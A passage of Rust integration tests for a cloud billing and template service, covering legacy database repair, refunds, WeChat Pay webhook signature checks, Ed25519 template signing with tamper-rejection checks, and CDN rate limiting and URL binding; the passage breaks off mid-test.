        // Part A: Legacy pre-0005 DB with alipay/wechat_pay currency='USD' and unlinked mgr_legacy/bat_legacy
        let upg_dir = TempDir::new("r10-r13-legacy");
        let upg_path = upg_dir.0.join("pre0005.sqlite");
        let now = Utc::now();
        let now_str = now.to_rfc3339();
        let exp_365 = (now + chrono::Duration::days(365)).to_rfc3339();
        {
            let db0 = CloudDb::open(&upg_path).unwrap();
            let conn = db0.conn.lock().unwrap();
            let pw = auth::hash_password("password123").unwrap();
            conn.execute(
                "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
                 VALUES ('usr_r10_cny', 'legacycny@r10.test', ?1, 1, 'active', 'user', ?2)",
                params![pw, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_r10_cny', 'active', ?1, ?2)",
                params![exp_365, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_r10_cny', ?1, ?1, 0, ?2)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            // Simulate pre-0005 legacy orders with wrong USD currency for alipay/wechat_pay
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_leg_ali', 'usr_r10_cny', 'membership_annual_15usd', 10800, 'USD', 0, 'paid', 'alipay', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_leg_wx', 'usr_r10_cny', 'relay_topup_1tb_3usd', 2200, 'USD', 0, 'paid', 'wechat_pay', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            // Insert legacy grants/batches with order_id = NULL as produced by 0005
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_r10_cny', 'usr_r10_cny', NULL, 365, ?1, ?1, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_r10_cny', 'usr_r10_cny', NULL, ?1, ?1, 0, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
        }

        // Re-opening runs 0006 repair: currency -> CNY & mgr_legacy/bat_legacy linked!
        let db_reopened = CloudDb::open(&upg_path).unwrap();
        {
            let conn = db_reopened.conn.lock().unwrap();
            let ali_cur: String = conn
                .query_row(
                    "SELECT currency FROM billing_orders WHERE order_id = 'ord_leg_ali'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let wx_cur: String = conn
                .query_row(
                    "SELECT currency FROM billing_orders WHERE order_id = 'ord_leg_wx'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(ali_cur, "CNY");
            assert_eq!(wx_cur, "CNY");

            let linked_mgr: Option<String> = conn
                .query_row(
                    "SELECT order_id FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_r10_cny'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let linked_bat: Option<String> = conn
                .query_row(
                    "SELECT order_id FROM quota_topup_batches WHERE batch_id = 'bat_legacy_usr_r10_cny'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(linked_mgr.as_deref(), Some("ord_leg_ali"));
            assert_eq!(linked_bat.as_deref(), Some("ord_leg_wx"));
        }

        let state = CloudState::new(
            db_reopened,
            upg_dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let login: serde_json::Value = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "legacycny@r10.test",
                "password": "password123"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tok = login["access_token"].as_str().unwrap().to_string();

        // Check CNY receipts show ¥108/年 + 1TB 官方中转 and ¥22 / 1TB
        let ali_rcpt: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/ord_leg_ali/receipt"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ali_rcpt["currency"], "CNY");
        assert!(ali_rcpt["description"]
            .as_str()
            .unwrap()
            .contains("¥108/年 + 1TB 官方中转"));

        let wx_rcpt: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/ord_leg_wx/receipt"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_rcpt["currency"], "CNY");
        assert!(wx_rcpt["description"]
            .as_str()
            .unwrap()
            .contains("¥22 / 1TB"));

        // Part B: Direct fallback refund when legacy mgr_legacy_* / bat_legacy_* still has order_id = NULL!
        let (uid2, tok2) = register_and_pay(&client, &base, "unlinked@r10.test", false).await;
        {
            let conn = state_ref.db.conn.lock().unwrap();
            let exp_730 = (Utc::now() + chrono::Duration::days(730)).to_rfc3339();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES (?1, 'active', ?2, ?3)",
                params![uid2, exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "UPDATE relay_quotas SET included_remaining_bytes = ?2, topup_remaining_bytes = ?2 WHERE user_id = ?1",
                params![uid2, db::ONE_TB_BYTES * 2],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_unlinked_mem1', ?1, 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_unlinked_mem2', ?1, 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_unlinked_top1', ?1, 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES (?1, ?2, NULL, 730, ?3, ?3, 'active', ?4, NULL)",
                params![format!("mgr_legacy_{uid2}"), uid2, db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES (?1, ?2, NULL, ?3, ?3, 0, 'active', ?4, NULL)",
                params![format!("bat_legacy_{uid2}"), uid2, db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
        }

        // Refund first annual order (730d -> 365d, 2TB -> 1TB)
        let r_m1 = client
            .post(format!("{base}/v1/admin/orders/ord_unlinked_mem1/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_m1.status(), StatusCode::OK);
        let me_m1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_m1["is_paid_member"], true);
        assert_eq!(me_m1["relay_included_bytes"], db::ONE_TB_BYTES);

        // Refund second annual order (365d <= 365 -> revoked, expired, 0 included bytes)
        let r_m2 = client
            .post(format!("{base}/v1/admin/orders/ord_unlinked_mem2/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_m2.status(), StatusCode::OK);
        let me_m2: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_m2["is_paid_member"], false);
        assert_eq!(me_m2["relay_included_bytes"], 0);

        // Refund one unlinked 1TB topup order (2TB -> 1TB)
        let r_t1 = client
            .post(format!("{base}/v1/admin/orders/ord_unlinked_top1/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_t1.status(), StatusCode::OK);
        let me_t1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_t1["relay_topup_bytes"], db::ONE_TB_BYTES);

        handle.abort();
    }

    #[tokio::test]
    async fn wechat_platform_serial_and_multi_cert_verification() {
        use crate::payment_providers::test_keys::{
            MERCHANT_PKCS8_PRIV, MERCHANT_SPKI_PUB, PLATFORM_SPKI_PUB,
        };

        let api_v3_key = "wpmmcc_wechat_v3_key_32bytes_ok!";
        let dir = TempDir::new("wx-serial-check");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_wechat_pay_v3_config(
            None,
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("MERCH_SER_1".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        )
        .with_wechat_platform_serial(Some("PLAT_EXPECTED_01".into()));

        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_u, tok) = register_and_pay(&client, &base, "wxser@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "wechat_pay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord = chk["order_id"].as_str().unwrap().to_string();

        let (env, sig) = build_wechat_v3_signed_envelope(
            api_v3_key,
            "TRANSACTION.SUCCESS",
            "transaction",
            "wxsernc12345",
            &serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx9999888877776666",
                "out_trade_no": ord,
                "transaction_id": "wx_ser_tx_1",
                "trade_state": "SUCCESS",
                "amount": { "total": 10800, "currency": "CNY" }
            }),
            now_ts,
            "wxserhdr1",
        );

        // 1. Missing Wechatpay-Serial -> 401
        let r_missing = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxserhdr1")
            .header("Wechatpay-Signature", &sig)
            .header("Content-Type", "application/json")
            .body(env.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_missing.status(), StatusCode::UNAUTHORIZED);

        // 2. Wrong Wechatpay-Serial -> 401
        let r_wrong = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxserhdr1")
            .header("Wechatpay-Signature", &sig)
            .header("Wechatpay-Serial", "PLAT_WRONG_99")
            .header("Content-Type", "application/json")
            .body(env.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_wrong.status(), StatusCode::UNAUTHORIZED);

        // 3. Exact matching Wechatpay-Serial -> 200 OK
        let r_ok = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxserhdr1")
            .header("Wechatpay-Signature", &sig)
            .header("Wechatpay-Serial", "PLAT_EXPECTED_01")
            .header("Content-Type", "application/json")
            .body(env)
            .send()
            .await
            .unwrap();
        assert_eq!(r_ok.status(), StatusCode::OK);
        handle.abort();

        // 4. Multi-cert map lookup by Wechatpay-Serial
        let dir2 = TempDir::new("wx-multicert");
        let db2 = CloudDb::open(&dir2.0.join("cloud.sqlite")).unwrap();
        let mut certs = BTreeMap::new();
        certs.insert("PLAT_CERT_A".to_string(), PLATFORM_SPKI_PUB.to_string());
        certs.insert("PLAT_CERT_B".to_string(), MERCHANT_SPKI_PUB.to_string());
        let state2 = CloudState::new(
            db2,
            dir2.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_wechat_pay_v3_config(
            None,
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("MERCH_SER_1".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            None,
            None,
        )
        .with_wechat_platform_certs(certs);
        let (base2, handle2) = spawn_cloud_with_state(state2).await;
        let (_u2, tok2) = register_and_pay(&client, &base2, "wxmc@pay.test", false).await;
        let chk2: serde_json::Value = client
            .post(format!("{base2}/v1/billing/checkout"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "wechat_pay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord2 = chk2["order_id"].as_str().unwrap().to_string();

        let plain2 = serde_json::to_vec(&serde_json::json!({
            "mchid": "1900009999",
            "appid": "wx9999888877776666",
            "out_trade_no": ord2,
            "transaction_id": "wx_mc_tx_2",
            "trade_state": "SUCCESS",
            "amount": { "total": 10800, "currency": "CNY" }
        }))
        .unwrap();
        let ct2 = payment_providers::wechat_aead_aes_256_gcm_encrypt(
            api_v3_key,
            "wxmcnc123456",
            "transaction",
            &plain2,
        )
        .unwrap();
        let env2 = serde_json::to_vec(&serde_json::json!({
            "id": "EV-WX-MC-2",
            "event_type": "TRANSACTION.SUCCESS",
            "resource": {
                "algorithm": "AEAD_AES_256_GCM",
                "ciphertext": ct2,
                "associated_data": "transaction",
                "nonce": "wxmcnc123456"
            }
        }))
        .unwrap();
        let mut msg2 = format!("{now_ts}\nwxmchdr2\n").into_bytes();
        msg2.extend_from_slice(&env2);
        msg2.push(b'\n');
        // Signed by MERCHANT_PKCS8_PRIV which matches PLAT_CERT_B!
        let sig_b = payment_providers::rsa_sha256_sign_b64(MERCHANT_PKCS8_PRIV, &msg2).unwrap();

        let r_unknown = client
            .post(format!("{base2}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxmchdr2")
            .header("Wechatpay-Signature", &sig_b)
            .header("Wechatpay-Serial", "PLAT_UNKNOWN")
            .header("Content-Type", "application/json")
            .body(env2.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_unknown.status(), StatusCode::UNAUTHORIZED);

        let r_cert_b = client
            .post(format!("{base2}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxmchdr2")
            .header("Wechatpay-Signature", &sig_b)
            .header("Wechatpay-Serial", "PLAT_CERT_B")
            .header("Content-Type", "application/json")
            .body(env2)
            .send()
            .await
            .unwrap();
        assert_eq!(r_cert_b.status(), StatusCode::OK);
        handle2.abort();
    }

    #[tokio::test]
    async fn cloud_template_ed25519_signing_on_acquire_and_cdn_download() {
        let (_dir, state, base, handle) = spawn_cloud("tpl-ed25519-sign").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let pub_resp: serde_json::Value = client
            .get(format!("{base}/v1/meta/template-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(pub_resp["ok"], true);
        assert_eq!(pub_resp["algorithm"], "ed25519");
        let meta_pub_b64 = pub_resp["public_key_b64"].as_str().unwrap().to_string();
        let community = state.template_public_key_b64();
        let official = state.official_template_public_key_b64();
        assert_eq!(meta_pub_b64, community, "compat: public_key_b64 defaults to community");
        assert_eq!(
            pub_resp["community_public_key_b64"].as_str().unwrap(),
            community
        );
        assert_eq!(
            pub_resp["official_public_key_b64"].as_str().unwrap(),
            official
        );
        assert_ne!(
            community, official,
            "META-PUBKEY-SPLIT: community and official template keys must be distinct"
        );
        assert_ne!(
            community,
            state.relay_public_key_b64(),
            "PUB-06: /v1/meta/template-public-key must not equal relay ticket key"
        );

        let kind_official: serde_json::Value = client
            .get(format!("{base}/v1/meta/template-public-key?kind=official"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            kind_official["public_key_b64"].as_str().unwrap(),
            official,
            "?kind=official selects official in public_key_b64"
        );
        assert_eq!(
            kind_official["community_public_key_b64"].as_str().unwrap(),
            community
        );
        assert_eq!(
            kind_official["official_public_key_b64"].as_str().unwrap(),
            official
        );

        let kind_community: serde_json::Value = client
            .get(format!("{base}/v1/meta/template-public-key?kind=community"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            kind_community["public_key_b64"].as_str().unwrap(),
            community
        );

        let (uid, tok) = register_and_pay(&client, &base, "signer@tpl.test", true).await;
        let pkg = make_spec_tplpkg("web", vec![]);
        let pub_tpl: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "signed-web-tpl",
                "name": "Signed Web Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_tpl["template_id"].as_str().unwrap().to_string();

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let pkg_sha = acq["package_sha256"].as_str().unwrap();
        let pkg_sig = acq["package_signature_b64"].as_str().unwrap();
        let reg_pub = acq["registry_public_key_b64"].as_str().unwrap();
        assert_eq!(reg_pub, meta_pub_b64);

        let is_official = acq["is_official"].as_bool().unwrap_or(false);
        let owner_id = acq["owner_id"].as_str().expect("acquire must wire owner_id");
        let visibility = acq["visibility"].as_str().expect("acquire must wire visibility");
        assert_eq!(visibility, "free_public");
        assert_eq!(owner_id, uid);
        let canonical = cloud_tpl_canonical_message_v2_1(
            &tpl_id, "1.0.0", pkg_sha, is_official, owner_id, visibility,
        );
        let pub_bytes = B64.decode(reg_pub.as_bytes()).unwrap();
        let sig_bytes = B64.decode(pkg_sig.as_bytes()).unwrap();
        let pk = ring::signature::UnparsedPublicKey::new(&ring::signature::ED25519, &pub_bytes);
        pk.verify(canonical.as_bytes(), &sig_bytes)
            .expect("acquire Ed25519 v2.1 signature must verify");
        // Flipping covered claims without resigning must fail-closed.
        assert!(
            pk.verify(
                cloud_tpl_canonical_message_v2_1(
                    &tpl_id, "1.0.0", pkg_sha, !is_official, owner_id, visibility,
                )
                .as_bytes(),
                &sig_bytes,
            )
            .is_err(),
            "tampered is_official must not verify under v2.1 envelope"
        );
        assert!(
            pk.verify(
                cloud_tpl_canonical_message_v2_1(
                    &tpl_id, "1.0.0", pkg_sha, is_official, "user_attacker", visibility,
                )
                .as_bytes(),
                &sig_bytes,
            )
            .is_err(),
            "tampered owner_id must not verify under v2.1 envelope"
        );
        assert!(
            pk.verify(
                cloud_tpl_canonical_message_v2_1(
                    &tpl_id, "1.0.0", pkg_sha, is_official, owner_id, "designated_paid",
                )
                .as_bytes(),
                &sig_bytes,
            )
            .is_err(),
            "tampered visibility must not verify under v2.1 envelope"
        );

        let cdn_url = format!("{base}{}", acq["download_url"].as_str().unwrap());
        let cdn_resp = client.get(cdn_url).send().await.unwrap();
        assert_eq!(cdn_resp.status(), StatusCode::OK);
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Sha256")
                .and_then(|v| v.to_str().ok()),
            Some(pkg_sha)
        );
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Signature")
                .and_then(|v| v.to_str().ok()),
            Some(pkg_sig)
        );
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Public-Key")
                .and_then(|v| v.to_str().ok()),
            Some(meta_pub_b64.as_str())
        );
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Owner-Id")
                .and_then(|v| v.to_str().ok()),
            Some(owner_id)
        );
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Visibility")
                .and_then(|v| v.to_str().ok()),
            Some(visibility)
        );

        handle.abort();
    }

    /// H05 / PUB-05 wired path: acquire emits v2.1; flipping owner_id/visibility without
    /// resign fails closed (same claims CDN headers must carry).
    #[tokio::test]
    async fn h05_acquire_cdn_signature_v2_1_owner_visibility_flip_fail_closed() {
        let (_dir, _state, base, handle) = spawn_cloud("h05-sig-v21-wire").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &base, "h05v21@tpl.test", true).await;
        let pkg = make_spec_tplpkg("web", vec![]);
        let pub_tpl: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "h05-v21-wire",
                "name": "H05 V21 Wire",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_tpl["template_id"].as_str().unwrap().to_string();

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let pkg_sha = acq["package_sha256"].as_str().unwrap();
        let pkg_sig = acq["package_signature_b64"].as_str().unwrap();
        let reg_pub = acq["registry_public_key_b64"].as_str().unwrap();
        let owner_id = acq["owner_id"].as_str().unwrap();
        let visibility = acq["visibility"].as_str().unwrap();
        assert_eq!(owner_id, uid);
        assert_eq!(visibility, "free_public");

        assert_eq!(
            verify_cloud_tpl_package_signature_v2_1(
                reg_pub, &tpl_id, "1.0.0", pkg_sha, pkg_sig, false, owner_id, visibility,
            ),
            Ok(false)
        );
        assert!(
            verify_cloud_tpl_package_signature_v2_1(
                reg_pub, &tpl_id, "1.0.0", pkg_sha, pkg_sig, false, "user_attacker", visibility,
            )
            .is_err()
        );
        assert!(
            verify_cloud_tpl_package_signature_v2_1(
                reg_pub,
                &tpl_id,
                "1.0.0",
                pkg_sha,
                pkg_sig,
                false,
                owner_id,
                "designated_paid",
            )
            .is_err()
        );

        let cdn_url = format!("{base}{}", acq["download_url"].as_str().unwrap());
        let cdn_resp = client.get(&cdn_url).send().await.unwrap();
        assert_eq!(cdn_resp.status(), StatusCode::OK);
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Owner-Id")
                .and_then(|v| v.to_str().ok()),
            Some(owner_id)
        );
        assert_eq!(
            cdn_resp
                .headers()
                .get("X-Template-Visibility")
                .and_then(|v| v.to_str().ok()),
            Some(visibility)
        );
        let cdn_sig = cdn_resp
            .headers()
            .get("X-Template-Signature")
            .and_then(|v| v.to_str().ok())
            .unwrap();
        assert_eq!(cdn_sig, pkg_sig);

        handle.abort();
    }

    #[tokio::test]
    async fn h05_cdn_download_rate_limit_by_signed_uid_and_ip_before_file_open() {
        let dir = TempDir::new("h05-cdn-limit");
        let state = CloudState::new(
            CloudDb::open_in_memory().unwrap(),
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_rate_limit_per_min(0) // Exercise CDN, not auth/acquire middleware.
        .with_cdn_download_limit_per_min(1)
        .with_trust_proxy_headers(true);
        let (base, handle) = spawn_cloud_with_state(state.clone()).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_, owner) = register_and_pay(&client, &base, "owner@cdn-limit.test", true).await;
        let pkg = make_spec_tplpkg("web", vec![]);
        let published: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner)
            .json(&serde_json::json!({
                "slug": "h05-cdn-limit", "name": "CDN limit", "profile": "web",
                "visibility": "free_public", "version": "1.0.0", "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        let id = published["template_id"].as_str().unwrap();
        let acquire = async |signed_in: bool| {
            let mut req = client.post(format!("{base}/v1/templates/{id}/acquire"));
            if signed_in {
                req = req.bearer_auth(&owner);
            }
            let acq: serde_json::Value = req
                .send()
                .await
                .unwrap()
                .error_for_status()
                .unwrap()
                .json()
                .await
                .unwrap();
            format!("{base}{}", acq["download_url"].as_str().unwrap())
        };
        let download = async |url: String, ip: &str| {
            client
                .get(url)
                .header("X-Forwarded-For", ip)
                .send()
                .await
                .unwrap()
        };
        async fn assert_limited(resp: reqwest::Response) {
            assert_eq!(resp.status(), StatusCode::TOO_MANY_REQUESTS);
            let retry: u64 = resp.headers()["Retry-After"]
                .to_str()
                .unwrap()
                .parse()
                .unwrap();
            assert!((1..=60).contains(&retry));
            let body: serde_json::Value = resp.json().await.unwrap();
            assert_eq!(body["code"], "RATE_LIMITED");
            assert_eq!(body["retry_after_secs"], retry);
        }

        let ip_a = "192.0.2.1";
        let ip_b = "192.0.2.2";
        let first = acquire(true).await;
        let ok = download(first.clone(), ip_a).await;
        assert_eq!(ok.status(), StatusCode::OK);
        assert_eq!(ok.bytes().await.unwrap().as_ref(), pkg.as_slice());
        // Even when saturated, a spent URL is an auth failure, not a 429.
        assert_eq!(
            download(first, ip_a).await.status(),
            StatusCode::UNAUTHORIZED
        );
        assert_limited(download(acquire(true).await, ip_b).await).await; // same signed uid
        assert_limited(download(acquire(false).await, ip_a).await).await; // same IP, no uid
        for fresh_ip in [ip_b, "192.0.2.3"] {
            assert_eq!(
                download(acquire(false).await, fresh_ip).await.status(),
                StatusCode::OK
            );
        }

        // Missing bytes would produce 404 if the handler reached File::open.
        let path: String = state
            .db
            .conn
            .lock()
            .unwrap()
            .query_row(
                "SELECT file_path FROM template_versions WHERE template_id = ?1 AND version = '1.0.0'",
                [id],
                |r| r.get(0),
            )
            .unwrap();
        fs::remove_file(path).unwrap();
        let limited = acquire(false).await;
        assert_limited(download(limited.clone(), ip_b).await).await;
        assert_eq!(
            download(limited, ip_b).await.status(),
            StatusCode::UNAUTHORIZED
        );
        handle.abort();
    }

    /// H05 / PUB-09: CDN HMAC binds acquiring user_id + nonce; paid acquire→CDN happy path
    /// stays intact; uid rebinding / missing nonce / expired / legacy (no uid+n) fail closed.
    #[tokio::test]
    async fn h05_cdn_user_nonce_binding_fail_closed() {
        let (_dir, state, base, handle) = spawn_cloud("h05-cdn-uid-nonce").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "h05-cdn-owner@bind.test", true).await;
        let (buyer_uid, buyer_tok) =
            register_and_pay(&client, &base, "h05-cdn-buyer@bind.test", true).await;
        let (other_uid, _other_tok) =
            register_and_pay(&client, &base, "h05-cdn-other@bind.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let paid_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-cdn-bind-paid",
                "name": "H05 CDN Bind Paid",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let paid_id = paid_pub["template_id"].as_str().unwrap().to_string();
        let grant: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/csv"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "csv_text": "email\nh05-cdn-buyer@bind.test\n" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(grant["granted_count"], 1);

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(acq["ok"], true);
        let download_path = acq["download_url"].as_str().unwrap();
        assert!(
            download_path.contains(&format!("uid={buyer_uid}")),
            "acquire CDN URL must bind buyer uid: {download_path}"
        );
        assert!(
            download_path.contains("&n=") || download_path.contains("?n="),
            "acquire CDN URL must include nonce: {download_path}"
        );

        // Happy path: paid acquire → CDN download without Bearer (core-bus contract).
        let ok = client
            .get(format!("{base}{download_path}"))
            .send()
            .await
            .unwrap();
        assert_eq!(ok.status(), StatusCode::OK, "paid acquire→CDN must succeed");

        // Parse query for adversarial mutations.
        let q = download_path.split('?').nth(1).expect("cdn query");
        let params: std::collections::HashMap<String, String> = q
            .split('&')
            .filter_map(|pair| {
                let mut it = pair.splitn(2, '=');
                Some((it.next()?.to_string(), it.next().unwrap_or("").to_string()))
            })
            .collect();
        let exp: i64 = params["exp"].parse().unwrap();
        let nonce = params["n"].clone();
        let sig = params["sig"].clone();

        // Rebind uid to another user without resigning → HMAC fail closed.
        let rebound = format!(
